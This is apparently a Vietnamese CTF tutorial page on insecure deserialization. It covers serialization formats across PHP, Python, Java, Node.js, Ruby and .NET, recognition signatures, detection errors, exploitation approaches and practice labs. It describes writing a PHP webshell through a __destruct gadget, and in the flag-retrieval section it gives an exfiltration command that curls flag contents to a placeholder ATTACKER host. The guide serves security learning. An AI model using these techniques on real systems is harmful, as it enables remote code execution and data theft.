# Insecure Deserialization

Tuần tự hoá (serialize) là biến một đối tượng trong bộ nhớ thành chuỗi byte để cất vào cookie, tệp, cơ sở dữ liệu hay gửi qua mạng. Giải tuần tự hoá (deserialize) là chiều ngược lại: đọc chuỗi và dựng lại đối tượng. Lỗ hổng xuất hiện khi server **giải tuần tự hoá dữ liệu do bạn gửi lên**. Khi đó bạn quyết định server dựng lại đối tượng của lớp nào, mang dữ liệu gì. Tệ hơn nữa, nhiều ngôn ngữ tự gọi một số phương thức đặc biệt trong lúc dựng hoặc huỷ đối tượng, và đó chính là cửa để chạy mã.

![Từ dữ liệu bạn gửi tới hàm nguy hiểm](hinh-anh/chuoi-gadget.svg)

> **Môi trường đã chạy thử:** PHP 7.4 và 8.3; Python 3.12 với pickle, PyYAML 5.3.1 và 6.0.4, jsonpickle 4.1; Node.js 22 với node-serialize 0.0.4, js-yaml 3.15 và 4.3; Java 21 (Eclipse Temurin); Ruby 3.4. Phần .NET và các chuỗi gadget dựng sẵn (PHPGGC, ysoserial) chưa thử, từng chỗ đều ghi rõ.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Ba hướng khai thác](#ba-hướng-khai-thác)
- [Chọn trang theo ngôn ngữ](#chọn-trang-theo-ngôn-ngữ)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Trang chi tiết](#trang-chi-tiết)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một trang PHP cất thông tin đăng nhập trong cookie:

```php
$user = unserialize(base64_decode($_COOKIE['user']));
if ($user->isAdmin) {
    echo file_get_contents('/flag.txt');
}
```

Giải base64 cookie, bạn thấy:

```text
O:4:"User":2:{s:4:"name";s:5:"guest";s:7:"isAdmin";b:0;}
```

Đổi `b:0` thành `b:1`, mã hoá base64 lại rồi gửi. Server dựng lại đối tượng `User` với `isAdmin` là `true` mà không hề kiểm tra gì. Đó là hướng dễ nhất: **sửa dữ liệu**.

Hướng thứ hai nguy hiểm hơn. PHP tự gọi `__destruct()` khi một đối tượng bị huỷ. Nếu mã nguồn có một lớp như sau:

```php
class Logger {
    public $file;
    public $data;
    function __destruct() {
        file_put_contents($this->file, $this->data);
    }
}
```

thì bạn gửi lên một đối tượng `Logger` với `file` là `/var/www/html/shell.php` và `data` là mã PHP. Server không cần dùng đối tượng đó vào việc gì cả, chỉ cần nó bị huỷ khi trang chạy xong là webshell đã được ghi (đã thử). Những lớp có sẵn trong mã mà bạn mượn để làm việc xấu như vậy gọi là **gadget**. Nối nhiều gadget lại với nhau thành **chuỗi gadget** (gadget chain), dân PHP hay gọi là chuỗi POP.

## Dấu hiệu nhận biết

Dữ liệu tuần tự hoá hay nằm ở cookie, trường ẩn trong form, tham số tên `data`, `state`, `token`, `session`, `obj`, các chức năng "xuất và nhập cấu hình", "lưu game", "khôi phục bản sao lưu", hoặc nằm khuất phía sau trong Redis, hàng đợi công việc.

| Bạn thấy | Base64 bắt đầu bằng | Định dạng | Đọc tiếp |
|---|---|---|---|
| `O:4:"User":2:{...}`, `a:2:{...}` | `Tzo` (đối tượng), `YTo` (mảng) | PHP `serialize` | [PHP](PHP.md) |
| Dữ liệu nhị phân lẫn chữ `posix`, `system`, `builtins` | `gASV`, `gAWV`, `gAN`, `gAJ` | Python pickle | [Python](Python.md) |
| `!!python/object` | | PyYAML | [Python](Python.md#pyyaml) |
| `{"py/object": ...}`, `{"py/reduce": ...}` | `eyJweS9` | jsonpickle | [Python](Python.md#jsonpickle) |
| Byte đầu `AC ED 00 05` | `rO0AB`, hoặc `H4sI` nếu đã nén gzip | Java | [Java](Java.md) |
| `_$$ND_FUNC$$_` | | node-serialize | [Node.js](NodeJS.md) |
| `!!js/function` | | js-yaml bản 3 | [Node.js](NodeJS.md#js-yaml) |
| Byte đầu `04 08` | `BAh` (`BAh7` là Hash, hay gặp trong cookie Rails) | Ruby Marshal | [Ruby và .NET](Ruby-va-DotNET.md#marshal) |
| `!ruby/object` | | YAML của Ruby | [Ruby và .NET](Ruby-va-DotNET.md#yaml-của-ruby) |
| Trường ẩn `__VIEWSTATE` | `/wE` | ASP.NET ViewState (chưa thử) | [Ruby và .NET](Ruby-va-DotNET.md#viewstate) |
| `"$type": "..."` trong JSON | | Json.NET (chưa thử) | [Ruby và .NET](Ruby-va-DotNET.md#jsonnet-với-type) |
| | `AAEAAAD/////` | .NET BinaryFormatter (chưa thử) | [Ruby và .NET](Ruby-va-DotNET.md#binaryformatter) |

## Phát hiện nhanh

1. **Giải mã** chuỗi khả nghi (giải mã URL, base64, có khi thêm gzip) bằng CyberChef, xem có tên lớp, tên thuộc tính nào không. Xem thêm [Mã hoá và giải mã](../00-Phuong-Phap/04-Ma-Hoa-Va-Giai-Ma.md).
2. **Cố tình làm hỏng**: gửi `hello world` (hoặc mã hoá base64 nếu chỗ đó nhận base64). Thông báo lỗi cho biết ngay hàm nào đang đọc dữ liệu, xem bảng dưới.
3. **Sửa một giá trị vô hại** (tên người dùng, một con số) mà vẫn giữ đúng định dạng. Trang hiện giá trị mới nghĩa là server tin dữ liệu này, không có chữ ký nào bảo vệ.
4. Dữ liệu đi kèm một chuỗi hex hay base64 nữa và sửa một byte là bị từ chối? Đó là chữ ký, phải có khoá mới ký lại được, xem [Cookie có chữ ký nhưng không phải JWT](../JWT/README.md#cookie-có-chữ-ký-nhưng-không-phải-jwt).

Thông báo lỗi khi gửi `hello world` (đã thử):

| Thông báo | Hàm đang đọc dữ liệu |
|---|---|
| `unserialize(): Error at offset 0 of 11 bytes` | PHP `unserialize`. PHP 8.3 báo ở mức Warning, bản cũ hơn chỉ là Notice nên hay bị ẩn |
| `_pickle.UnpicklingError: ...` | Python `pickle.loads` |
| `java.io.StreamCorruptedException: invalid stream header: 68656C6C` | Java `ObjectInputStream` (`68656C6C` là 4 byte đầu bạn gửi, dạng hex) |
| `TypeError: incompatible marshal file format (can't be read)` | Ruby `Marshal.load` |
| `SyntaxError: Unexpected token 'h', "hello world" is not valid JSON` | Node.js, node-serialize hoặc `JSON.parse` |

## Ba hướng khai thác

1. **Sửa dữ liệu.** Đổi quyền, đổi ID người dùng, đổi kiểu dữ liệu để lách phép so sánh. Không cần gadget nào, ngôn ngữ nào cũng dùng được. Luôn thử hướng này trước.
2. **Dùng gadget trong mã của bài.** Bài cho mã nguồn thì đọc kỹ các lớp có phương thức tự chạy: `__destruct`, `__wakeup`, `__toString` với PHP, `readObject` với Java. Nối chúng lại cho tới một hàm nguy hiểm như `system`, `eval`, `file_put_contents`, `include`.
3. **Dùng chuỗi gadget dựng sẵn của thư viện.** Server dùng framework hay thư viện quen thuộc (Laravel, Monolog, Apache Commons Collections...) thì người khác đã tìm sẵn chuỗi gadget. Có công cụ tạo payload chạy offline trên máy bạn: PHPGGC cho PHP, ysoserial cho Java, ysoserial.net cho .NET. Mỗi lần chạy chỉ in ra một payload, không gửi gì tới server.

Python và Node.js dễ hơn cả: pickle gọi được **bất kỳ hàm nào** import được, node-serialize thì `eval` thẳng mã của bạn. Chỉ cần server đọc dữ liệu của bạn là chạy được mã, khỏi tìm gadget.

## Chọn trang theo ngôn ngữ

| Ngôn ngữ | Hàm nguy hiểm | Chạy mã cần gì |
|---|---|---|
| [PHP](PHP.md) | `unserialize()`, `phar://` trên PHP 7, session dùng hai bộ tuần tự hoá khác nhau | Một chuỗi gadget, trong mã của bài hoặc trong thư viện |
| [Python](Python.md) | `pickle.loads`, `yaml.load` với `Loader` không an toàn, `jsonpickle.decode` | Không cần gì thêm |
| [Java](Java.md) | `ObjectInputStream.readObject()` | Gadget có trong classpath: mã của bài, Commons Collections... |
| [Node.js](NodeJS.md) | `unserialize()` của node-serialize, `load()` của js-yaml bản 3 | Không cần gì thêm |
| [Ruby](Ruby-va-DotNET.md) | `Marshal.load`, `YAML.unsafe_load` | Chuỗi gadget khớp phiên bản Ruby |
| [.NET](Ruby-va-DotNET.md#net) | `BinaryFormatter`, ViewState, Json.NET bật `TypeNameHandling` | Chuỗi gadget dựng sẵn |

## Khi không thấy kết quả

- **Payload chạy mà không thấy gì:** phần lớn khai thác deserialization là "mù". Kiểm tra bằng tác dụng phụ: `sleep 5` rồi đo thời gian, `curl` hoặc tra DNS tới địa chỉ bạn theo dõi, xem [Đưa dữ liệu ra ngoài](../00-Phuong-Phap/05-Dua-Du-Lieu-Ra-Ngoai.md#kênh-5-qua-kết-nối-ra-ngoài-oob). Java có sẵn URLDNS chỉ để làm việc này.
- **Lỗi định dạng:** kiểm tra lại độ dài chuỗi (PHP đếm theo byte, mỗi chữ tiếng Việt có dấu chiếm 2 đến 3 byte), mã hoá URL các ký tự `;`, `+`, `=`, `"` khi đặt vào cookie, và phân biệt base64 thường với base64 URL-safe (dùng `-_` thay cho `+/`).
- **Lỗi không tìm thấy lớp hoặc lớp không khớp:** tên lớp phải gồm cả namespace (PHP `App\Models\User`, Java `com.example.User`). Java còn đòi trùng `serialVersionUID`.
- **Sửa xong bị từ chối:** dữ liệu có chữ ký hoặc được mã hoá. Đi tìm khoá: đọc tệp cấu hình qua LFI, hoặc bẻ khoá yếu offline.
- **Payload Python tạo trên Windows không chạy:** xem [mục này](Python.md#payload-tạo-trên-windows-không-chạy-trên-linux).

## Lấy flag

- Sửa dữ liệu thành admin rồi vào trang quản trị, hoặc đổi ID sang tài khoản đang giữ flag.
- Có RCE: đọc flag rồi làm tiếp theo [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md).
- RCE mù: ghi kết quả vào thư mục web (`cat /flag* > /var/www/html/f.txt`) rồi mở tệp đó, hoặc gửi ra ngoài: `curl ATTACKER/?d=$(cat /flag* | base64 -w0)`.

## Trang chi tiết

- [PHP](PHP.md): đọc hiểu chuỗi serialize, sửa kiểu dữ liệu, magic method, chuỗi POP, tham chiếu `R:`, fast destruct, phar, session, PHPGGC.
- [Python](Python.md): pickle (cả viết tay và vượt Unpickler giới hạn lớp), PyYAML, jsonpickle.
- [Java](Java.md): sửa đối tượng, lớp có `readObject`, mẹo cho `Runtime.exec`, URLDNS, ysoserial.
- [Node.js](NodeJS.md): node-serialize, js-yaml bản 3.
- [Ruby và .NET](Ruby-va-DotNET.md): Marshal, YAML của Ruby, ViewState, BinaryFormatter, Json.NET.

## Luyện tập

- [PortSwigger Web Security Academy: Insecure deserialization](https://portswigger.net/web-security/deserialization) (10 lab: sửa đối tượng, sửa kiểu dữ liệu, lợi dụng chức năng có sẵn, chèn đối tượng PHP tuỳ ý, Java với Apache Commons, PHP với chuỗi gadget dựng sẵn, Ruby với chuỗi gadget đã công bố, tự dựng chuỗi gadget Java, tự dựng chuỗi gadget PHP, phar).
- TryHackMe: phòng "Insecure Deserialisation".
- picoCTF: "Super Serial" (PHP).

## Tham khảo

- [PayloadsAllTheThings: Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
- [PortSwigger: Insecure deserialization](https://portswigger.net/web-security/deserialization)
- [HackTricks: Deserialization](https://hacktricks.wiki/en/pentesting-web/deserialization/index.html)
- [OWASP: Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
